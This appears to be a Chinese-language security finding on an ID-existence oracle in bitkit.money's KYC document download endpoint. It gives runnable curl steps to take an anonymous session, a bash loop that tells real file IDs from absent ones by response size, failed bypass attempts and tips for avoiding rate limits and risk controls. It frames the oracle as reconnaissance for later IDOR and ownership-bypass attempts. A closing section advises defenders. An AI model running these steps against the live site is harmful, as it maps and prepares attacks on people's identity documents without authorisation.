# bitkit.money KYC 证件下载接口（premium_site_action-usvedoc.html）文件 id 存在性 oracle

## 1. 结论

`/premium_site_action-usvedoc.html` 是 KYC 证件文件的下载端点。服务端**先按 id 查库、再判归属**，两个失败分支的响应体不同：

| 情形 | 响应 | 体积 | `<title>` |
|---|---|---|---|
| 文件**存在**，但当前会话不是属主 | HTTP 200 `text/html; charset=UTF-8` | **427B** | `Ошибка! Доступ запрещен` |
| 文件**不存在** | HTTP 200 `text/html; charset=UTF-8` | **367B** | `Ошибка!` |

两者 HTTP 状态码相同（都是 200），但体积与 title 稳定可分 → 构成**零凭据文件 id 存在性 oracle**：任意匿名会话即可判定任意 `id` 在 KYC 证件库中是否真实存在，从而泄露证件库规模与提交时序。

注意：这不是"绕过下载"，只是存在性差异。所有试图把 427B 变成 200 文件流的手段（参数污染、尾随空格、追加申请单号）均被拒，说明鉴权本身没弱到可绕，剩下的信号只有错误语义。

## 2. 前置条件

1. **零账号零凭据**：`GET /` 即可拿到 `Set-Cookie: PHPSESSID=...`，并从返回 HTML 中提取一个会话级 `yid=...`。
2. **yid 必须与自身 PHPSESSID 同会话**。偷用他人 `yid` 会得到
   `{"status":"error","status_text":"Системная ошибка (код: anticsfr)"}` —— 看到 `anticsfr` 就是会话错配，回第 1 步重取。
3. **直连**：`curl --noproxy '*'`。走 mitm/平台代理可能改写 content-length，让 427/367 判据失真（假阴性/假阳性）。
4. **串行且 ≥1.2s 间隔**，避免被判为扫描。
5. 只做**点值抽样**（几个已知 id + 1 个超大阴性对照），不要整段区间暴力扫描。

## 3. 会话获取（步骤 1）

```http
GET / HTTP/2
Host: bitkit.money
User-Agent: <桌面 Chrome UA>
```

```http
HTTP/2 200
set-cookie: PHPSESSID=<anon-session>

... HTML 中 ... yid=<14 位 hex> ...
```

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -k --noproxy '*' -c cj.txt -A "$UA" "https://bitkit.money/" -o home.html
YID=$(grep -oE 'yid=[0-9a-f]{8,}' home.html | head -1 | cut -d= -f2)
```

## 4. 判定请求（步骤 2：两发标定 + 一发阴性对照）

```http
GET /premium_site_action-usvedoc.html?meth=post&yid=<YID>&ynd=0&lang=ru&id=<FILE_ID> HTTP/2
Host: bitkit.money
Cookie: PHPSESSID=<同会话>
User-Agent: <桌面 Chrome UA>
```

实测回显（匿名会话，无任何登录 Cookie）：

```http
HTTP/2 200
content-type: text/html; charset=UTF-8

<html lang="ru-RU" dir="ltr"><head><title>Ошибка! Доступ запрещен</title>...
```

```http
HTTP/2 200
content-type: text/html; charset=UTF-8

<html lang="ru-RU" dir="ltr"><head><title>Ошибка!</title>...
```

判定脚本：

```bash
for ID in 4192 4193 99999999; do
  curl -sS -k --noproxy '*' -b cj.txt -A "$UA" \
    -D "hdr_$ID.txt" -o "body_$ID.html" \
    "https://bitkit.money/premium_site_action-usvedoc.html?meth=post&yid=$YID&ynd=0&lang=ru&id=$ID"
  printf '%s -> %sB  %s\n' "$ID" "$(wc -c < "body_$ID.html")" \
    "$(grep -oE '<title>[^<]*' "body_$ID.html" | head -1)"
  sleep 1.2
done
```

## 5. 判据表

| 观测 | 含义 | 动作 |
|---|---|---|
| `427B` + `<title>Ошибка! Доступ запрещен</title>` | **文件存在**（当前会话非属主） | 记录该 id 为真实存在 |
| `367B` + `<title>Ошибка!</title>` | **文件不存在** | 记录为不存在 |
| `436B` | 参数被污染 / 被归一化后拒绝（如 `id=4192&id=4191`、追加 `theid=`） | 不是业务结论，修正参数重发 |
| JSON `{"status":"error","status_text":"Системная ошибка (код: anticsfr)"}` | yid 与 PHPSESSID 不同会话 | 回第 1 步重取 yid |
| HTTP 429 / CF 挑战页 | 触发限速 | 退避，别加大并发 |

**铁律：错误分支与成功分支都是 HTTP 200，不要用 HTTP 状态码判定；427/367 必须在同一次运行内重新标定，不要抄死值。**

## 6. 必做的对照（否则结论不成立）

1. **阴性对照**：取一个大到不可能存在的 id（如 `99999999`、`4192000`），必须返回 `367B「Ошибка!」`。
   - 若超大 id 也返回 427B → 说明 427B 是"所有未知 id 的通用页"，oracle 作废。
2. **阳性对照（决定性）**：用**属主会话**请求同一个 id，应返回真实文件流：

```http
HTTP/2 200
content-type: application/octet-stream
content-length: 94
content-disposition: attachment; filename=1794492783_probe998.png
```

   落盘后尾部标记（本次为 `PROBE998UNIQUEMARKER`）字节级一致 → 证明该 id 确实存在，427B 分支确为"存在但非属主"。

## 7. 已证否的绕过路线（别再重复试）

| 尝试 | 结果 |
|---|---|
| `id=4192&id=4191`（参数污染） | 436B 拒绝 |
| `id=4192%20`（尾随空格） | 427B 拒绝（仍走存在但非属主分支） |
| `id=4191&theid=7`（追加属主申请单号参数） | 436B 拒绝 |

即：没有可绕的弱校验，本条价值仅在于错误语义泄露的存在性。

## 8. 影响

- 零凭据枚举 KYC 证件库中真实存在的 file id（证件库规模、提交时序、增长速度）。
- 为后续定向验证提供**精确打击面**：只对确认存在的 id 做归属校验绕过/IDOR/弱会话验证尝试，避免盲扫触发风控。
- 单独不构成数据泄露（非属主仍是 427B），因此严重度定为 low；但作为侦察原语与 KYC 数据面测绘信号很有用。

## 9. 常见失败原因

1. 用了别处的 `yid`（跨会话）→ `anticsfr`，看起来像接口坏了。
2. 每次请求重抓首页换了 PHPSESSID，但手里还是旧 yid → 会话错配。
3. 走代理（未加 `--noproxy '*'`）→ content-length 被改写，427/367 判据失真。
4. 只跑目标 id、不做超大 id 阴性对照 → 可能把通用错误页当成 oracle。
5. 并发过快 → 触发限速/挑战页，误判为"不可达"。
6. 换了一次运行却沿用上一轮的 427/367 字节数（模板/语言包变更会漂移）→ 必须在同轮重新标定。

## 10. 处置建议（给防守方）

- 统一两类失败的响应体与长度：无论"无权限"还是"不存在"，一律返回同一页面/同一长度，最好同时引入随机化 padding。
- 对 usvedoc 类下载端点加统一速率限制与会话级访问审计；文件 id 改为不可枚举的随机标识（UUID/随机串），而不是自增整数。